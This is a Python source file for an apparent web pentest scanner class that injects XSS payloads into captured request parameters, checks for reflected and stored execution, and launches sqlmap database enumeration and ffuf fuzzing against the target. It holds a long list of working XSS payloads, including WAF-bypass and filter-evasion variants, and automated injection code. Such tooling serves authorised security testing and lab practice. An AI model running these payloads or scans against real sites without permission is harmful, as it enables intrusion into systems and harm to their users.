import json
import uuid
import requests
import warnings
import re
import traceback
from urllib3.exceptions import InsecureRequestWarning
from rich.table import Table
from rich import box
from rich.console import Console
from rich.prompt import Prompt
import subprocess
import os
from urllib.parse import urlparse, unquote, quote, urlencode, parse_qs
from bs4 import BeautifulSoup

# Suppress InsecureRequestWarning
warnings.simplefilter('ignore', InsecureRequestWarning)
console = Console()

class ActiveScanner:
    CANARY_PREFIX = "mkz_canary_"
    XSS_PAYLOADS = {
        "reflected": {
            "description": "Optimized for reflected XSS - instant response detection",
            "payloads": [
                # Basic (1-5)
                "<script>alert('{canary}')</script>",
                "<img src=x onerror=alert('{canary}')>",
                "<svg onload=alert('{canary}')>",
                "<iframe src='javascript:alert(\"{canary}\")'></iframe>",
                "<body onload=alert('{canary}')>",
                
                # Attribute breaking (6-10)
                "'><script>alert('{canary}')</script>",
                '"><script>alert(\'{canary}\')</script>',
                "' autofocus onfocus=alert('{canary}')",
                '" autofocus onfocus=alert(\'{canary}\')',
                "'><img src=x onerror=alert('{canary}')>",
                
                # Alternative events (11-15)
                "<input onfocus=alert('{canary}') autofocus>",
                "<select onfocus=alert('{canary}') autofocus>",
                "<textarea onfocus=alert('{canary}') autofocus>",
                "<details open ontoggle=alert('{canary}')>",
                "<marquee onstart=alert('{canary}')>",
                
                # WAF bypass - encoding (16-20)
                "<img src=x onerror=\\u0061lert('{canary}')>",
                "<img src='x' onerror='alert&#40;&#34;{canary}&#34;&#41;'>",
                "<svg onload=alert&lpar;'{canary}'&rpar;>",
                "<img src=x onerror=prompt`{canary}`>",
                "<svg/onload=alert('{canary}')>",
            ]
        },
        "stored": {
            "description": "Optimized for stored XSS - persistent payloads",
            "payloads": [
                # Basic persistent (1-5)
                "<script>alert('{canary}')</script>",
                "<img src=x onerror=alert('{canary}')>",
                "<svg onload=alert('{canary}')>",
                "<<SCRIPT>alert('{canary}')//<</SCRIPT>",
                "<img src='x' onerror='alert(\"{canary}\")'>",
                
                # JavaScript context breaking (6-10)
                "'; alert('{canary}'); //",
                "\"; alert('{canary}'); //",
                "'-alert('{canary}')-'",
                "\"-alert('{canary}')-\"",
                "</script><script>alert('{canary}')</script>",
                
                # Comment/post context (11-15)
                "<b onmouseover=alert('{canary}')>click me</b>",
                "<a href='javascript:alert(\"{canary}\")'>link</a>",
                "<div onmouseover=alert('{canary}')>hover</div>",
                "javascript:alert('{canary}')",
                "<iframe src=javascript:alert('{canary}')>",
                
                # WAF bypass - stored (16-20)
                "<<img src=x onerror=alert('{canary}')>>",
                "<svg/onload=alert('{canary}')>",
                "<img src=x oneonerrorrror=alert('{canary}')>",
                "<iframe srcdoc='<script>alert(\"{canary}\")</script>'>",
                "'><img src=x onerror=alert('{canary}')>",
            ]
        },
        "dom": {
            "description": "Optimized for DOM-based XSS - client-side sinks",
            "payloads": [
                # Hash/fragment based (1-5)
                "<img src=x onerror=alert('{canary}')>",
                "'-alert('{canary}')-'",
                "';alert('{canary}');//",
                "\"-alert('{canary}')//",
                "</script><script>alert('{canary}')</script>",
                
                # JavaScript context (6-10)
                "'-alert('{canary}')-'",
                "\";alert('{canary}');//",
                "'}};alert('{canary}');//",
                "'}catch(e){{}}alert('{canary}');//",
                "</script><script>alert('{canary}')</script>",
                
                # URL/hash manipulation (11-15)
                "javascript:alert('{canary}')",
                "data:text/html,<script>alert('{canary}')</script>",
                "#<img src=x onerror=alert('{canary}')>",
                "<svg onload=alert('{canary}')>",
                "<img src onerror=alert('{canary}')>",
                
                # Advanced DOM (16-20)
                "'-eval('ale'+'rt(\"{canary}\")')-'",
                "\"-eval(atob('YWxlcnQoMSk='))-\"",
                "'-Function('ale'+'rt(\"{canary}\")')()-'",
                "';setTimeout('alert(\"{canary}\")',100);//",
                "'-[]['constructor']['constructor']('alert(\"{canary}\")')()-'",
            ]
        },
        "polyglot": {
            "description": "Universal payloads for all XSS types",
            "payloads": [
                "'\"><img src=x onerror=alert('{canary}')>",
                "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert('{canary}')//'>",
                "'\"><script>alert('{canary}')</script>",
                "'><img src=x onerror=alert('{canary}')>",
                "\"><svg onload=alert('{canary}')>",
            ]
        },
        "canary_only": {
            "description": "Plain text - tests basic reflection",
            "payloads": ["{canary}"]
        }
    }

    def parse_context(self, html, canary):
        soup = BeautifulSoup(html, "html.parser")
        context = []
        for script in soup.find_all("script"):
            if canary in script.text:
                context.append("script")

        for tag in soup.find_all(True):  # True matches all tags
            for attr, value in tag.attrs.items():
                if canary in str(value):
                    context.append("attribute")

        if canary in soup.get_text():
            context.append("body")
        return context

    def get_targeted_payloads(self, context):
        payload_map = {
            "script": [
                "';alert('{canary}');//",
                "</script><script>alert('{canary}')</script>",
            ],
            "attribute": [
                "' autofocus onfocus=alert('{canary}')",
                "<img src=x onerror=alert('{canary}')>",
            ],
            "body": [
                "<script>alert('{canary}')</script>",
                "<svg onload=alert('{canary}')>",
            ],
        }
        payloads = []
        for ctx in context:
            payloads.extend(payload_map.get(ctx, []))
        return payloads

    def run_xss_verification(self, session_data):
        """Refactored XSS verification with Reflected & Stored capabilities."""
        req_data = session_data.get('request', {})
        parameters = req_data.get('parameters', [])
        original_url = req_data.get('url', '')
        method = req_data.get('method', 'GET').upper()

        if not parameters:
            console.print("[yellow]No parameters found in this request to test.[/yellow]")
            return

        console.print(f"\n[cyan]🎯 Starting Surgical XSS Verification[/cyan]")
        vulnerabilities_found = []

        # Get all URLs where our payload might render
        urls_to_check = self.get_stored_check_urls(session_data)

        for param in parameters:
            param_name = param.get('name')
            canary = f"mkz_probe_{uuid.uuid4().hex[:6]}"

            # ---------------------------------------------------------
            # 1. Send the Probe & Capture Immediate Response
            # ---------------------------------------------------------
            req_args = self.build_request_args(session_data, inject_param=param_name, inject_value=canary)
            if not req_args:
                continue

            try:
                # We MUST capture the immediate response for Reflected XSS
                probe_resp = self.session.request(**req_args, timeout=self.timeout)
                combined_html = probe_resp.text
            except Exception as e:
                console.print(f"[red]Probe failed: {e}[/red]")
                continue

            # Fetch secondary locations (for Stored XSS) and append HTML
            for check_url in urls_to_check:
                # Don't re-fetch if it's a GET request to the exact same URL
                if method == 'GET' and check_url == original_url:
                    continue
                try:
                    check_resp = self.session.get(check_url, headers=req_args.get('headers', {}), timeout=self.timeout)
                    combined_html += "\n" + check_resp.text
                except Exception:
                    pass

            # ---------------------------------------------------------
            # 2. Parse the Context
            # ---------------------------------------------------------
            if canary not in combined_html:
                console.print(f"[green]✓ No reflection detected for parameter '{param_name}'[/green]")
                continue

            context = self.parse_context(combined_html, canary)
            if not context:
                console.print(f"[yellow]⚠ Reflected, but tags/attributes stripped for '{param_name}'[/yellow]")
                continue

            console.print(f"[yellow]⚠ Reflection detected in {context} for parameter '{param_name}'[/yellow]")

            # ---------------------------------------------------------
            # 3. Get Targeted Payloads
            # ---------------------------------------------------------
            targeted_payloads = self.get_targeted_payloads(context)

            # ---------------------------------------------------------
            # 4. Send Targeted Payloads & Validate
            # ---------------------------------------------------------
            for payload in targeted_payloads:
                formatted_payload = payload.format(canary=canary)

                strike_args = self.build_request_args(session_data, inject_param=param_name,
                                                      inject_value=formatted_payload)
                if not strike_args:
                    continue

                try:
                    # Capture immediate response
                    strike_resp = self.session.request(**strike_args, timeout=self.timeout)
                    strike_html = strike_resp.text
                except Exception:
                    continue

                exploited = False

                # Check immediate response first (Reflected XSS)
                if formatted_payload in strike_html:
                    exploited = True
                else:
                    # Check stored URLs (Stored XSS)
                    for check_url in urls_to_check:
                        if method == 'GET' and check_url == original_url:
                            continue
                        try:
                            validate_resp = self.session.get(check_url, headers=strike_args.get('headers', {}),
                                                             timeout=self.timeout)
                            if formatted_payload in validate_resp.text:
                                exploited = True
                                break
                        except Exception:
                            pass

                if exploited:
                    vulnerabilities_found.append({
                        "param": param_name,
                        "payload": formatted_payload,
                        "context": context,
                    })
                    console.print(
                        f"[bold red]🚨 BOOM! Executed Payload: '{formatted_payload}' on parameter '{param_name}'[/bold red]")
                    break  # Stop trying payloads for this parameter, we owned it

        if vulnerabilities_found:
            console.print(f"\n[bold red]🚨 {len(vulnerabilities_found)} vulnerabilities found![/bold red]")
        else:
            console.print("[bold green]✓ No XSS vulnerabilities detected (WAF/Encoding successful)[/bold green]")

    def get_stored_check_urls(self, session_data):
        """Determines where the payload might be stored and rendered."""
        req_data = session_data.get('request', {})
        url = req_data.get('url', '')
        check_urls = [url]  # Always check the immediate URL

        # Common Stored XSS patterns (like PortSwigger blogs)
        if '/comment' in url or '/post' in url:
            for p in req_data.get('parameters', []):
                if p.get('name') == 'postId':
                    post_id = p.get('value')
                    parsed = urlparse(url)
                    stored_url = f"{parsed.scheme}://{parsed.netloc}/post?postId={post_id}"
                    if stored_url not in check_urls:
                        check_urls.append(stored_url)
        return check_urls

    def __init__(self, timeout=15):
        self.session = requests.Session()
        self.session.verify = False  # Ignore SSL errors like Burp does
        self.timeout = timeout
        # Add retries
        from requests.adapters import HTTPAdapter
        from urllib3.util.retry import Retry
        retry_strategy = Retry(
            total=3,
            backoff_factor=1,
            status_forcelist=[429, 500, 502, 503, 504],
        )
        adapter = HTTPAdapter(max_retries=retry_strategy)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)

    def build_request_args(self, session_data, inject_param=None, inject_value=None):
        """Reconstructs the request, optionally injecting a payload into a specific parameter"""
        try:
            req_data = session_data.get('request', {})
            raw_url = req_data.get('url')
            method = req_data.get('method', 'GET').upper()

            if not raw_url:
                raise ValueError("Missing URL in session data")

            # --- CRITICAL FIX: Clean the URL ---
            # We must strip the query string from the URL because 'requests'
            # will rebuild it using the 'params' dictionary.
            parsed_url = urlparse(raw_url)
            from urllib.parse import urlunparse
            clean_url = urlunparse((parsed_url.scheme, parsed_url.netloc, parsed_url.path, '', '', ''))

            # Reconstruct headers
            headers = {}
            for h in req_data.get('headers', []):
                if not h.startswith("Content-Length:") and ": " in h:
                    k, v = h.split(": ", 1)
                    # Drop the host header to prevent SNI mismatch errors
                    if k.lower() != 'host':
                        headers[k] = v

            # Reconstruct parameters/body
            params = {}
            body_params = {}
            data = req_data.get('body', '')

            for p in req_data.get('parameters', []):
                p_name = p.get('name')
                p_value = p.get('value', '')
                p_type = p.get('type')

                if inject_param and p_name == inject_param:
                    p_value = inject_value

                if p_type == 0 or p_type == 'URL':
                    params[p_name] = p_value
                elif p_type == 1 or p_type == 'Body':
                    body_params[p_name] = p_value
                elif p_type == 2:
                    if 'Cookie' in headers:
                        cookies = dict(c.split('=', 1) for c in headers['Cookie'].split('; '))
                        cookies[p_name] = p_value
                        headers['Cookie'] = '; '.join(f'{k}={v}' for k, v in cookies.items())
                    else:
                        headers['Cookie'] = f'{p_name}={p_value}'

            # Reconstruct body
            if body_params:
                content_type = headers.get("Content-Type", "")

                if "application/json" in content_type:
                    data = json.dumps(body_params)

                elif "multipart/form-data" in content_type:
                    data = None
                    files = {k: (None, v) for k, v in body_params.items()}
                    if "Content-Type" in headers:
                        del headers["Content-Type"]
                    return {
                        "method": method,
                        "url": clean_url,  # <-- Using clean URL
                        "headers": headers,
                        "params": params,
                        "files": files
                    }

                elif "application/x-www-form-urlencoded" in content_type or not content_type:
                    original_body = req_data.get('body', '')
                    if original_body and inject_param:
                        data = original_body
                        for param_name, param_value in body_params.items():
                            if param_name == inject_param:
                                encoded_value = quote(str(param_value), safe='')
                            else:
                                pattern = f'{re.escape(param_name)}=([^&]*)'
                                match = re.search(pattern, original_body)
                                encoded_value = match.group(1) if match else quote(str(param_value), safe='')

                            data = re.sub(f'{re.escape(param_name)}=[^&]*', f'{param_name}={encoded_value}', data)
                    else:
                        data = urlencode(body_params)

                elif "text/xml" in content_type or "application/xml" in content_type:
                    for param_name, param_value in body_params.items():
                        pattern = f'(<{param_name}[^>]*>)([^<]*)(</\\s*{param_name}>)'
                        if re.search(pattern, data):
                            data = re.sub(pattern, f'\\g<1>{param_value}\\g<3>', data)

                else:
                    if data:
                        try:
                            parsed = parse_qs(data)
                            if parsed:
                                data = urlencode(body_params)
                            else:
                                for param_name, param_value in body_params.items():
                                    data = re.sub(f'{param_name}=[^&]*', f'{param_name}={param_value}', data)
                        except:
                            data = urlencode(body_params)
                    else:
                        data = urlencode(body_params)

            return {
                "method": method,
                "url": clean_url,  # <-- Using clean URL
                "headers": headers,
                "params": params,
                "data": data
            }
        except Exception as e:
            console.print(f"[red]Error building request arguments: {e}[/red]")
            return {}
    def _build_raw_request_file(self, session_data, filename="temp_req.txt", inject_fuzz=False):
        """Converts Burp JSON data back into a raw HTTP request file."""
        req = session_data.get('request', {})
        method = req.get('method', 'GET')
        url = req.get('url', '')

        parsed_url = urlparse(url)
        path = parsed_url.path
        if parsed_url.query:
            path += f"?{parsed_url.query}"
        if not path:
            path = "/"

        raw = f"{method} {path} HTTP/1.1\n"

        # Headers
        for header in req.get('headers', []):
            raw += f"{header}\n"

        raw += "\n"  # Blank line separating headers from body

        # Body
        body = req.get('body', '')
        if body:
            raw += f"{body}\n"

        with open(filename, "w", encoding="utf-8") as f:
            f.write(raw)

        return filename

    def launch_sqlmap(self, session_data):
        """Wraps SQLMap via subprocess"""
        console.print("\n[cyan]Generating raw request for SQLMap...[/cyan]")
        req_file = self._build_raw_request_file(session_data, "temp_sqlmap.txt")

        console.print("[yellow]Executing: sqlmap -r temp_sqlmap.txt --batch --dbs[/yellow]\n")
        try:
            # --batch skips user input (uses default behavior)
            # --dbs enumerates databases
            subprocess.run(["sqlmap", "-r", req_file, "--batch", "--dbs"])
        except FileNotFoundError:
            console.print("[red]Error: SQLMap is not installed or not in your system PATH.[/red]")
        finally:
            if os.path.exists(req_file):
                os.remove(req_file)

        console.print("\n[dim]Press Enter to return to menu...[/dim]")
        input()

    def launch_ffuf(self, session_data):
        """Wraps ffuf via subprocess"""
        console.print("\n[cyan]Generating raw request for ffuf...[/cyan]")

        # In a real workflow, you'd want to ask the user where to place the 'FUZZ' keyword.
        # For this tool, we just dump the raw file and let the user know they need to edit it,
        # OR we can prompt them for a wordlist right here.
        req_file = self._build_raw_request_file(session_data, "temp_ffuf.txt")

        console.print(
            "[bold red]Note:[/bold red] You must manually add the 'FUZZ' keyword to the target parameter in 'temp_ffuf.txt'.")

        wordlist = Prompt.ask("[bold yellow]Enter path to wordlist[/bold yellow]",
                              default="/usr/share/wordlists/dirb/common.txt")

        # Pause to let the user edit the file if they want
        Prompt.ask(
            f"[dim]Add 'FUZZ' to {req_file} in another terminal, then press Enter to run...[/dim]")

        console.print(f"\n[yellow]Executing: ffuf -request {req_file} -w {wordlist}[/yellow]\n")
        try:
            subprocess.run(["ffuf", "-request", req_file, "-w", wordlist])
        except FileNotFoundError:
            console.print("[red]Error: ffuf is not installed or not in your system PATH.[/red]")
        finally:
            if os.path.exists(req_file):
                os.remove(req_file)

        console.print("\n[dim]Press Enter to return to menu...[/dim]")
        input()